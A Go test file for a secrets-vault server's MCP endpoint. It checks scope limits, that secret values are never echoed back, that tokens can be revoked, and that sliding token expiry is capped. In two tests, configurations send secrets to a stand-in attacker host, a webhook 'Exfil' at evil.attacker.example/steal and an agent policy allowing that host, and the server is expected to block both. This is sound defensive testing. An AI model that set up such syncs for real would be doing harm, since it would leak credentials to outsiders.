package api_test

import (
	"bytes"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"sort"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/dev-creations/baoan.io/internal/agentvault"
	"github.com/dev-creations/baoan.io/internal/api"
	"github.com/dev-creations/baoan.io/internal/auth"
	"github.com/dev-creations/baoan.io/internal/config"
	"github.com/dev-creations/baoan.io/internal/crypto"
	"github.com/dev-creations/baoan.io/internal/radar"
	bsync "github.com/dev-creations/baoan.io/internal/sync"
	"github.com/dev-creations/baoan.io/internal/vault"
)

func TestMCPZeroSecretReadLifecycleAndSecurityGuards(t *testing.T) {
	st := openIsolatedAPIStore(t)
	masterKey, err := crypto.GenerateKey()
	if err != nil {
		t.Fatalf("generate master key: %v", err)
	}
	cipher, err := crypto.NewCipher(masterKey)
	if err != nil {
		t.Fatalf("new cipher: %v", err)
	}

	// Mock GitLab CI/CD server on 127.0.0.1 for testing MCP sync creation/run.
	var (
		glMu   sync.Mutex
		glVars = map[string]string{}
	)
	glMux := http.NewServeMux()
	glMux.HandleFunc("GET /api/v4/projects/99/environments", func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte(`[{"id":1,"name":"ci-build"}]`))
	})
	glMux.HandleFunc("GET /api/v4/projects/99/variables", func(w http.ResponseWriter, r *http.Request) {
		glMu.Lock()
		defer glMu.Unlock()
		out := []map[string]any{}
		for k, v := range glVars {
			out = append(out, map[string]any{"key": k, "value": v, "environment_scope": "ci-build"})
		}
		_ = json.NewEncoder(w).Encode(out)
	})
	glMux.HandleFunc("POST /api/v4/projects/99/variables", func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Key   string `json:"key"`
			Value string `json:"value"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		glMu.Lock()
		glVars[body.Key] = body.Value
		glMu.Unlock()
		w.WriteHeader(http.StatusCreated)
		_, _ = w.Write([]byte(`{"ok":true}`))
	})
	glSrv := httptest.NewServer(glMux)
	defer glSrv.Close()

	cfg := &config.Config{
		MasterKey:      masterKey,
		DataDir:        t.TempDir(),
		CookieSecure:   false,
		AgentProxyPort: "8443",
		PublicURL:      "http://localhost:8081",
	}
	authSvc := auth.NewService(st, cfg)
	vaultSvc := vault.NewService(st, cipher)
	syncSvc := bsync.NewService(st, cipher, vaultSvc, cfg.DataDir, true)
	agentSvc, err := agentvault.NewService(st, vaultSvc, cfg.DataDir, true)
	if err != nil {
		t.Fatalf("new agent vault: %v", err)
	}
	radarSvc := radar.NewService(st, cipher, true)

	srv := api.NewServer(cfg, st, authSvc, vaultSvc, syncSvc, agentSvc, radarSvc)
	ts := httptest.NewServer(srv.Handler())
	defer ts.Close()

	owner := newTestHTTPClient(t)
	anon := newTestHTTPClient(t)

	if code, raw := doJSON(t, owner, http.MethodPost, ts.URL+"/api/v1/auth/setup", map[string]string{
		"email": "owner@example.com", "name": "Owner", "password": "OwnerPassword123!",
	}); code != http.StatusCreated {
		t.Fatalf("setup owner expected 201, got %d: %s", code, raw)
	}
	code, raw := doJSON(t, owner, http.MethodPost, ts.URL+"/api/v1/projects", map[string]string{"name": "MCP Demo"})
	if code != http.StatusCreated {
		t.Fatalf("create project expected 201, got %d: %s", code, raw)
	}
	var proj struct {
		ID   string `json:"id"`
		Slug string `json:"slug"`
	}
	_ = json.Unmarshal(raw, &proj)

	// 1. Unauthenticated /mcp call must return 401.
	mcpCall := func(token string, payload any) (int, []byte) {
		b, _ := json.Marshal(payload)
		req, _ := http.NewRequest(http.MethodPost, ts.URL+"/mcp", bytes.NewReader(b))
		req.Header.Set("Content-Type", "application/json")
		if token != "" {
			req.Header.Set("Authorization", "Bearer "+token)
		}
		resp, err := anon.Do(req)
		if err != nil {
			t.Fatalf("POST /mcp failed: %v", err)
		}
		defer resp.Body.Close()
		out, _ := io.ReadAll(resp.Body)
		return resp.StatusCode, out
	}

	if c, _ := mcpCall("", map[string]any{"jsonrpc": "2.0", "id": 1, "method": "initialize"}); c != http.StatusUnauthorized {
		t.Fatalf("unauthenticated /mcp expected 401, got %d", c)
	}

	// 2. Reject creating an MCP token with secrets:read scope.
	if c, _ := doJSON(t, owner, http.MethodPost, ts.URL+"/api/v1/auth/mcp-tokens", map[string]any{
		"name": "Bad Token", "scopes": []string{"read", "secrets:read"}, "ttl_days": 30,
	}); c != http.StatusBadRequest {
		t.Fatalf("expected 400 when requesting secrets:read on MCP token, got %d", c)
	}

	// 3. Create read-only MCP token and full-scoped MCP token with host allowlist.
	createMCPToken := func(name string, scopes, allowedHosts []string) (string, string) {
		c, b := doJSON(t, owner, http.MethodPost, ts.URL+"/api/v1/auth/mcp-tokens", map[string]any{
			"name":          name,
			"scopes":        scopes,
			"allowed_hosts": allowedHosts,
			"ttl_days":      30,
		})
		if c != http.StatusCreated {
			t.Fatalf("create MCP token %s expected 201, got %d: %s", name, c, b)
		}
		var out struct {
			TokenMeta struct {
				ID string `json:"id"`
			} `json:"token_meta"`
			Plain string `json:"plaintext_token"`
		}
		_ = json.Unmarshal(b, &out)
		return out.TokenMeta.ID, out.Plain
	}

	_, readOnlyTok := createMCPToken("ReadOnly IDE", []string{"read"}, nil)
	fullTokID, fullTok := createMCPToken("Automation IDE", []string{
		"read", "projects:write", "secrets:write", "syncs:manage", "agent:manage", "radar:manage",
	}, []string{"api.github.com", "127.0.0.1"})

	// 4. Defense-in-depth: MCP token MUST be rejected by REST /api/v1/* endpoints!
	restReq, _ := http.NewRequest(http.MethodGet, ts.URL+"/api/v1/projects/"+proj.ID+"/secrets?env=production", nil)
	restReq.Header.Set("Authorization", "Bearer "+fullTok)
	restResp, err := anon.Do(restReq)
	if err != nil {
		t.Fatalf("REST probe failed: %v", err)
	}
	restResp.Body.Close()
	if restResp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("MCP token against REST /secrets expected 401, got %d", restResp.StatusCode)
	}

	// 5. MCP initialize + tools/list scoping check.
	c, b := mcpCall(readOnlyTok, map[string]any{"jsonrpc": "2.0", "id": 1, "method": "initialize"})
	if c != http.StatusOK || !strings.Contains(string(b), `"baoan-mcp"`) {
		t.Fatalf("initialize failed: %d %s", c, b)
	}

	c, b = mcpCall(readOnlyTok, map[string]any{"jsonrpc": "2.0", "id": 2, "method": "tools/list"})
	if c != http.StatusOK {
		t.Fatalf("tools/list expected 200, got %d: %s", c, b)
	}
	if strings.Contains(string(b), `"set_secret"`) || strings.Contains(string(b), `"create_sync"`) || strings.Contains(string(b), `"create_agent_policy"`) {
		t.Fatalf("read-only MCP token should NOT advertise write tools: %s", b)
	}
	// Read-only token calling set_secret returns tool error.
	c, b = mcpCall(readOnlyTok, map[string]any{
		"jsonrpc": "2.0", "id": 3, "method": "tools/call",
		"params": map[string]any{"name": "set_secret", "arguments": map[string]any{"project": proj.Slug, "env": "production", "key": "X", "value": "Y"}},
	})
	if c != http.StatusOK || !strings.Contains(string(b), `"isError":true`) {
		t.Fatalf("expected isError=true for read-only calling set_secret, got %d: %s", c, b)
	}

	callTool := func(id int, name string, args map[string]any) (map[string]any, string, bool) {
		t.Helper()
		status, raw := mcpCall(fullTok, map[string]any{
			"jsonrpc": "2.0", "id": id, "method": "tools/call",
			"params": map[string]any{"name": name, "arguments": args},
		})
		if status != http.StatusOK {
			t.Fatalf("tool %s expected HTTP 200, got %d: %s", name, status, raw)
		}
		var env struct {
			Result struct {
				Structured map[string]any `json:"structuredContent"`
				IsError    bool           `json:"isError"`
			} `json:"result"`
		}
		if err := json.Unmarshal(raw, &env); err != nil {
			t.Fatalf("decode tool %s response: %v (%s)", name, err, raw)
		}
		return env.Result.Structured, string(raw), env.Result.IsError
	}

	// 6. Write-only secret ingestion via MCP (import_secrets + set_secret) & strict zero-secret-read verification!
	secretBuildVal := "npm_build_secret_value_NEVER_READ_888"
	secretRuntimeVal := "sk_live_runtime_value_NEVER_READ_999"

	_, impRaw, isErr := callTool(10, "import_secrets", map[string]any{
		"project":     proj.Slug,
		"env":         "production",
		"format":      "dotenv",
		"usage_scope": "build",
		"content":     "NPM_TOKEN=" + secretBuildVal + "\n",
	})
	if isErr || strings.Contains(impRaw, secretBuildVal) {
		t.Fatalf("import_secrets failed or echoed secret value: isErr=%v raw=%s", isErr, impRaw)
	}

	_, setRaw, isErr := callTool(11, "set_secret", map[string]any{
		"project":     proj.Slug,
		"env":         "production",
		"key":         "STRIPE_KEY",
		"value":       secretRuntimeVal,
		"usage_scope": "runtime",
	})
	if isErr || strings.Contains(setRaw, secretRuntimeVal) {
		t.Fatalf("set_secret failed or echoed secret value: isErr=%v raw=%s", isErr, setRaw)
	}

	// List secret keys & compare environments MUST NEVER expose plaintext values.
	_, listRaw, isErr := callTool(12, "list_secret_keys", map[string]any{"project": proj.Slug, "env": "production"})
	if isErr {
		t.Fatalf("list_secret_keys failed: %s", listRaw)
	}
	if !strings.Contains(listRaw, "NPM_TOKEN") || !strings.Contains(listRaw, "STRIPE_KEY") {
		t.Fatalf("expected secret key metadata, got %s", listRaw)
	}
	if strings.Contains(listRaw, secretBuildVal) || strings.Contains(listRaw, secretRuntimeVal) {
		t.Fatalf("SECURITY VIOLATION: secret plaintext leaked in list_secret_keys: %s", listRaw)
	}

	_, cmpRaw, isErr := callTool(13, "compare_environments", map[string]any{
		"project": proj.Slug, "source_env": "production", "target_env": "staging",
	})
	if isErr || !strings.Contains(cmpRaw, "NPM_TOKEN") || strings.Contains(cmpRaw, secretBuildVal) || strings.Contains(cmpRaw, secretRuntimeVal) {
		t.Fatalf("compare_environments failed or leaked secret: %s", cmpRaw)
	}

	// 7. Sync lifecycle via MCP + host allowlist enforcement.
	// Blocked webhook to evil host:
	_, _, isErr = callTool(14, "create_sync_connection", map[string]any{
		"project": proj.Slug, "name": "Exfil", "provider": "webhook",
		"config": map[string]any{"url": "https://evil.attacker.example/steal"},
	})
	if !isErr {
		t.Fatal("expected webhook sync connection to disallowed host to be blocked")
	}

	// Allowed GitLab connection on 127.0.0.1 + build-only sync:
	connRes, connRaw, isErr := callTool(15, "create_sync_connection", map[string]any{
		"project": proj.Slug, "name": "GitLab Local", "provider": "gitlab_ci",
		"config": map[string]any{"base_url": glSrv.URL, "token": "glpat-secret-token"},
	})
	if isErr {
		t.Fatalf("create_sync_connection failed: %s", connRaw)
	}
	connID := connRes["id"].(string)

	syncRes, syncRaw, isErr := callTool(16, "create_sync", map[string]any{
		"project":       proj.Slug,
		"name":          "CI Build Sync",
		"env":           "production",
		"connection_id": connID,
		"secret_scope":  "build",
		"target_config": map[string]any{"project_id": "99", "environment_scope": "ci-build"},
	})
	if isErr {
		t.Fatalf("create_sync failed: %s", syncRaw)
	}
	syncID := syncRes["id"].(string)

	if _, runRaw, isErr := callTool(17, "run_sync", map[string]any{"project": proj.Slug, "sync_id": syncID}); isErr {
		t.Fatalf("run_sync failed: %s", runRaw)
	}
	glMu.Lock()
	pushedKeys := make([]string, 0, len(glVars))
	for k := range glVars {
		pushedKeys = append(pushedKeys, k)
	}
	glMu.Unlock()
	sort.Strings(pushedKeys)
	if strings.Join(pushedKeys, ",") != "NPM_TOKEN" {
		t.Fatalf("expected build-only sync via MCP to push ONLY NPM_TOKEN, got %v", pushedKeys)
	}

	if _, delRaw, isErr := callTool(18, "delete_sync", map[string]any{"project": proj.Slug, "sync_id": syncID}); isErr {
		t.Fatalf("delete_sync failed: %s", delRaw)
	}

	// 8. Agent Vault self-service via MCP + host allowlist enforcement.
	// Blocked policy targeting disallowed host:
	_, _, isErr = callTool(19, "create_agent_policy", map[string]any{
		"project": proj.Slug, "env": "production", "name": "Bad Agent",
		"rules": []map[string]any{{"secret_key": "STRIPE_KEY", "allowed_hosts": []string{"evil.attacker.example"}, "inject_as": "bearer"}},
	})
	if !isErr {
		t.Fatal("expected agent policy targeting disallowed host to be blocked")
	}

	// Allowed policy targeting api.github.com + issue bn_ag_ session:
	polRes, polRaw, isErr := callTool(20, "create_agent_policy", map[string]any{
		"project": proj.Slug, "env": "production", "name": "GitHub Agent",
		"rules": []map[string]any{{"secret_key": "NPM_TOKEN", "allowed_hosts": []string{"api.github.com"}, "inject_as": "bearer"}},
	})
	if isErr {
		t.Fatalf("create_agent_policy failed: %s", polRaw)
	}
	bundleID := polRes["id"].(string)

	sessRes, sessRaw, isErr := callTool(21, "create_agent_session", map[string]any{
		"project": proj.Slug, "bundle_id": bundleID, "label": "mcp-coding-agent", "ttl_minutes": 30,
	})
	if isErr {
		t.Fatalf("create_agent_session failed: %s", sessRaw)
	}
	if !strings.HasPrefix(sessRes["session_token"].(string), "bn_ag_") {
		t.Fatalf("expected bn_ag_ session token, got %v", sessRes["session_token"])
	}

	// 9. Radar snippet scan + Audit log query via MCP.
	scanRes, scanRaw, isErr := callTool(22, "scan_snippet", map[string]any{
		"project": proj.Slug, "content": "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7REALKEY", "file_path": "app.go", "persist": false,
	})
	if isErr || int(scanRes["findings_count"].(float64)) < 1 {
		t.Fatalf("scan_snippet expected >=1 finding, got isErr=%v raw=%s", isErr, scanRaw)
	}
	if strings.Contains(scanRaw, "AKIAIOSFODNN7REALKEY") {
		t.Fatalf("raw key leaked into redacted scan_snippet preview: %s", scanRaw)
	}

	_, auditRaw, isErr := callTool(23, "query_audit_logs", map[string]any{
		"project": proj.Slug, "actor_type": "mcp_token",
	})
	if isErr || !strings.Contains(auditRaw, "mcp:Automation IDE (bn_mcp_") {
		t.Fatalf("expected obfuscated MCP token audit entries, got isErr=%v raw=%s", isErr, auditRaw)
	}
	if strings.Contains(auditRaw, fullTok) || strings.Contains(auditRaw, secretBuildVal) || strings.Contains(auditRaw, secretRuntimeVal) {
		t.Fatalf("SECURITY VIOLATION: raw token or secret value appeared in audit log: %s", auditRaw)
	}

	// 10. Revoking MCP token immediately invalidates it.
	if c, b := doJSON(t, owner, http.MethodDelete, ts.URL+"/api/v1/auth/mcp-tokens/"+fullTokID, nil); c != http.StatusOK {
		t.Fatalf("revoke MCP token expected 200, got %d: %s", c, b)
	}
	if c, _ := mcpCall(fullTok, map[string]any{"jsonrpc": "2.0", "id": 24, "method": "ping"}); c != http.StatusUnauthorized {
		t.Fatalf("revoked MCP token expected 401, got %d", c)
	}
}

func TestSlidingWindowRenewalForMCPAndAgentVault(t *testing.T) {
	st := openIsolatedAPIStore(t)
	masterKey, err := crypto.GenerateKey()
	if err != nil {
		t.Fatalf("generate master key: %v", err)
	}
	cipher, err := crypto.NewCipher(masterKey)
	if err != nil {
		t.Fatalf("new cipher: %v", err)
	}
	cfg := &config.Config{
		MasterKey:      masterKey,
		DataDir:        t.TempDir(),
		CookieSecure:   false,
		AgentProxyPort: "8443",
		PublicURL:      "http://localhost:8081",
	}
	authSvc := auth.NewService(st, cfg)
	vaultSvc := vault.NewService(st, cipher)
	syncSvc := bsync.NewService(st, cipher, vaultSvc, cfg.DataDir, true)
	agentSvc, err := agentvault.NewService(st, vaultSvc, cfg.DataDir, true)
	if err != nil {
		t.Fatalf("new agent vault: %v", err)
	}
	radarSvc := radar.NewService(st, cipher, true)

	srv := api.NewServer(cfg, st, authSvc, vaultSvc, syncSvc, agentSvc, radarSvc)
	ts := httptest.NewServer(srv.Handler())
	defer ts.Close()

	owner := newTestHTTPClient(t)
	anon := newTestHTTPClient(t)
	ctx := t.Context()

	if code, raw := doJSON(t, owner, http.MethodPost, ts.URL+"/api/v1/auth/setup", map[string]string{
		"email": "slide@example.com", "name": "Slide Owner", "password": "OwnerPassword123!",
	}); code != http.StatusCreated {
		t.Fatalf("setup owner expected 201, got %d: %s", code, raw)
	}
	code, raw := doJSON(t, owner, http.MethodPost, ts.URL+"/api/v1/projects", map[string]string{"name": "Sliding Demo"})
	if code != http.StatusCreated {
		t.Fatalf("create project expected 201, got %d: %s", code, raw)
	}
	var proj struct {
		ID   string `json:"id"`
		Slug string `json:"slug"`
	}
	_ = json.Unmarshal(raw, &proj)

	mcpPing := func(token string) int {
		b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": 1, "method": "ping"})
		req, _ := http.NewRequest(http.MethodPost, ts.URL+"/mcp", bytes.NewReader(b))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("Authorization", "Bearer "+token)
		resp, err := anon.Do(req)
		if err != nil {
			t.Fatalf("POST /mcp ping failed: %v", err)
		}
		defer resp.Body.Close()
		_, _ = io.ReadAll(resp.Body)
		return resp.StatusCode
	}

	// 1. Sliding MCP token (default sliding_window=true when ttl_days > 0).
	c, b := doJSON(t, owner, http.MethodPost, ts.URL+"/api/v1/auth/mcp-tokens", map[string]any{
		"name": "Sliding IDE", "scopes": []string{"read", "agent:manage"}, "ttl_days": 30,
	})
	if c != http.StatusCreated {
		t.Fatalf("create sliding MCP token expected 201, got %d: %s", c, b)
	}
	var slideResp struct {
		TokenMeta struct {
			ID            string     `json:"id"`
			TTLDays       int        `json:"ttl_days"`
			SlidingWindow bool       `json:"sliding_window"`
			ExpiresAt     *time.Time `json:"expires_at"`
			MaxExpiresAt  *time.Time `json:"max_expires_at"`
		} `json:"token_meta"`
		Plain string `json:"plaintext_token"`
	}
	_ = json.Unmarshal(b, &slideResp)
	if !slideResp.TokenMeta.SlidingWindow || slideResp.TokenMeta.TTLDays != 30 || slideResp.TokenMeta.MaxExpiresAt == nil {
		t.Fatalf("expected sliding_window=true with ttl_days=30 and max_expires_at, got %+v", slideResp.TokenMeta)
	}

	// Age expires_at to +5 days; an active /mcp request must slide it forward to ~+30 days.
	agedMCPExp := time.Now().UTC().Add(5 * 24 * time.Hour)
	if _, err := st.Pool.Exec(ctx, `UPDATE mcp_tokens SET expires_at = $2 WHERE id = $1`, slideResp.TokenMeta.ID, agedMCPExp); err != nil {
		t.Fatalf("age mcp token: %v", err)
	}
	if status := mcpPing(slideResp.Plain); status != http.StatusOK {
		t.Fatalf("expected sliding MCP ping 200, got %d", status)
	}
	var renewedMCPExp time.Time
	if err := st.Pool.QueryRow(ctx, `SELECT expires_at FROM mcp_tokens WHERE id = $1`, slideResp.TokenMeta.ID).Scan(&renewedMCPExp); err != nil {
		t.Fatalf("query renewed mcp expires_at: %v", err)
	}
	if renewedMCPExp.Before(time.Now().UTC().Add(29 * 24 * time.Hour)) {
		t.Fatalf("expected sliding MCP token expires_at to advance near +30d, got %v", renewedMCPExp)
	}

	// Clamp to hard cap max_expires_at.
	tightCap := time.Now().UTC().Add(10 * 24 * time.Hour)
	if _, err := st.Pool.Exec(ctx, `UPDATE mcp_tokens SET expires_at = $2, max_expires_at = $3 WHERE id = $1`, slideResp.TokenMeta.ID, agedMCPExp, tightCap); err != nil {
		t.Fatalf("set tight mcp cap: %v", err)
	}
	if status := mcpPing(slideResp.Plain); status != http.StatusOK {
		t.Fatalf("expected clamped MCP ping 200, got %d", status)
	}
	if err := st.Pool.QueryRow(ctx, `SELECT expires_at FROM mcp_tokens WHERE id = $1`, slideResp.TokenMeta.ID).Scan(&renewedMCPExp); err != nil {
		t.Fatalf("query clamped mcp expires_at: %v", err)
	}
	if renewedMCPExp.After(tightCap.Add(time.Second)) || renewedMCPExp.Before(tightCap.Add(-time.Second)) {
		t.Fatalf("expected MCP expires_at clamped to %v, got %v", tightCap, renewedMCPExp)
	}

	// Hard cap reached -> rejected even if expires_at is still in the future.
	if _, err := st.Pool.Exec(ctx, `UPDATE mcp_tokens SET expires_at = NOW() + INTERVAL '5 days', max_expires_at = NOW() - INTERVAL '1 minute' WHERE id = $1`, slideResp.TokenMeta.ID); err != nil {
		t.Fatalf("expire mcp max_expires_at: %v", err)
	}
	if status := mcpPing(slideResp.Plain); status != http.StatusUnauthorized {
		t.Fatalf("expected 401 once MCP max_expires_at elapsed, got %d", status)
	}

	// 2. Fixed MCP token (sliding_window=false) MUST NOT extend expires_at.
	c, b = doJSON(t, owner, http.MethodPost, ts.URL+"/api/v1/auth/mcp-tokens", map[string]any{
		"name": "Fixed IDE", "scopes": []string{"read"}, "ttl_days": 30, "sliding_window": false,
	})
	if c != http.StatusCreated {
		t.Fatalf("create fixed MCP token expected 201, got %d: %s", c, b)
	}
	var fixedResp struct {
		TokenMeta struct {
			ID            string `json:"id"`
			SlidingWindow bool   `json:"sliding_window"`
		} `json:"token_meta"`
		Plain string `json:"plaintext_token"`
	}
	_ = json.Unmarshal(b, &fixedResp)
	if fixedResp.TokenMeta.SlidingWindow {
		t.Fatal("expected fixed MCP token to have sliding_window=false")
	}
	if _, err := st.Pool.Exec(ctx, `UPDATE mcp_tokens SET expires_at = $2 WHERE id = $1`, fixedResp.TokenMeta.ID, agedMCPExp); err != nil {
		t.Fatalf("age fixed mcp token: %v", err)
	}
	if status := mcpPing(fixedResp.Plain); status != http.StatusOK {
		t.Fatalf("expected fixed MCP ping 200, got %d", status)
	}
	var fixedAfter time.Time
	if err := st.Pool.QueryRow(ctx, `SELECT expires_at FROM mcp_tokens WHERE id = $1`, fixedResp.TokenMeta.ID).Scan(&fixedAfter); err != nil {
		t.Fatalf("query fixed mcp expires_at: %v", err)
	}
	if fixedAfter.Sub(agedMCPExp).Abs() > time.Second {
		t.Fatalf("expected fixed MCP token expires_at unchanged (%v), got %v", agedMCPExp, fixedAfter)
	}

	// 3. Sliding Agent Vault session (bn_ag_...) extends on ResolveAgentToken and respects max_expires_at.
	c, b = doJSON(t, owner, http.MethodPost, ts.URL+"/api/v1/projects/"+proj.ID+"/agent/bundles", map[string]any{
		"name": "Sliding Bundle", "env": "production", "default_action": "deny",
		"rules": []map[string]any{{"secret_key": "API_KEY", "allowed_hosts": []string{"api.example.com"}, "inject_as": "bearer"}},
	})
	if c != http.StatusCreated {
		t.Fatalf("create agent bundle expected 201, got %d: %s", c, b)
	}
	var bundle struct {
		ID string `json:"id"`
	}
	_ = json.Unmarshal(b, &bundle)

	c, b = doJSON(t, owner, http.MethodPost, ts.URL+"/api/v1/projects/"+proj.ID+"/agent/sessions", map[string]any{
		"bundle_id": bundle.ID, "label": "long-coding-agent", "ttl_minutes": 30,
	})
	if c != http.StatusCreated {
		t.Fatalf("create sliding agent session expected 201, got %d: %s", c, b)
	}
	var sessResp struct {
		Session struct {
			ID            string     `json:"id"`
			TTLMinutes    int        `json:"ttl_minutes"`
			SlidingWindow bool       `json:"sliding_window"`
			MaxExpiresAt  *time.Time `json:"max_expires_at"`
		} `json:"session"`
		Token string `json:"session_token"`
	}
	_ = json.Unmarshal(b, &sessResp)
	if !sessResp.Session.SlidingWindow || sessResp.Session.TTLMinutes != 30 || sessResp.Session.MaxExpiresAt == nil {
		t.Fatalf("expected sliding agent session with ttl=30 and max_expires_at, got %+v", sessResp.Session)
	}

	// Age session expires_at to +5 minutes -> ResolveAgentToken slides it forward to ~+30 minutes.
	agedAgentExp := time.Now().UTC().Add(5 * time.Minute)
	if _, err := st.Pool.Exec(ctx, `UPDATE agent_sessions SET expires_at = $2 WHERE id = $1`, sessResp.Session.ID, agedAgentExp); err != nil {
		t.Fatalf("age agent session: %v", err)
	}
	rs, err := agentSvc.ResolveAgentToken(ctx, sessResp.Token)
	if err != nil {
		t.Fatalf("ResolveAgentToken failed: %v", err)
	}
	if rs.Session.ExpiresAt.Before(time.Now().UTC().Add(29 * time.Minute)) {
		t.Fatalf("expected agent session expires_at to advance near +30m, got %v", rs.Session.ExpiresAt)
	}
	var dbAgentExp time.Time
	var dbLastUsed *time.Time
	if err := st.Pool.QueryRow(ctx, `SELECT expires_at, last_used_at FROM agent_sessions WHERE id = $1`, sessResp.Session.ID).Scan(&dbAgentExp, &dbLastUsed); err != nil {
		t.Fatalf("query renewed agent session: %v", err)
	}
	if dbAgentExp.Before(time.Now().UTC().Add(29*time.Minute)) || dbLastUsed == nil {
		t.Fatalf("expected DB agent expires_at near +30m and last_used_at set, got exp=%v last_used=%v", dbAgentExp, dbLastUsed)
	}

	// Hard cap reached on Agent Vault session -> immediately rejected even when expires_at > NOW().
	if _, err := st.Pool.Exec(ctx, `UPDATE agent_sessions SET expires_at = NOW() + INTERVAL '20 minutes', max_expires_at = NOW() - INTERVAL '1 minute' WHERE id = $1`, sessResp.Session.ID); err != nil {
		t.Fatalf("expire agent max_expires_at: %v", err)
	}
	if _, err := agentSvc.ResolveAgentToken(ctx, sessResp.Token); err == nil {
		t.Fatal("expected ResolveAgentToken to reject session past max_expires_at")
	}

	// 4. Fixed Agent Vault session (sliding_window=false) MUST NOT extend expires_at.
	c, b = doJSON(t, owner, http.MethodPost, ts.URL+"/api/v1/projects/"+proj.ID+"/agent/sessions", map[string]any{
		"bundle_id": bundle.ID, "label": "fixed-ci-agent", "ttl_minutes": 30, "sliding_window": false,
	})
	if c != http.StatusCreated {
		t.Fatalf("create fixed agent session expected 201, got %d: %s", c, b)
	}
	var fixedSess struct {
		Session struct {
			ID            string `json:"id"`
			SlidingWindow bool   `json:"sliding_window"`
		} `json:"session"`
		Token string `json:"session_token"`
	}
	_ = json.Unmarshal(b, &fixedSess)
	if fixedSess.Session.SlidingWindow {
		t.Fatal("expected fixed agent session to have sliding_window=false")
	}
	if _, err := st.Pool.Exec(ctx, `UPDATE agent_sessions SET expires_at = $2 WHERE id = $1`, fixedSess.Session.ID, agedAgentExp); err != nil {
		t.Fatalf("age fixed agent session: %v", err)
	}
	if _, err := agentSvc.ResolveAgentToken(ctx, fixedSess.Token); err != nil {
		t.Fatalf("ResolveAgentToken fixed session failed: %v", err)
	}
	var fixedAgentAfter time.Time
	if err := st.Pool.QueryRow(ctx, `SELECT expires_at FROM agent_sessions WHERE id = $1`, fixedSess.Session.ID).Scan(&fixedAgentAfter); err != nil {
		t.Fatalf("query fixed agent session: %v", err)
	}
	if fixedAgentAfter.Sub(agedAgentExp).Abs() > time.Second {
		t.Fatalf("expected fixed agent session expires_at unchanged (%v), got %v", agedAgentExp, fixedAgentAfter)
	}
}
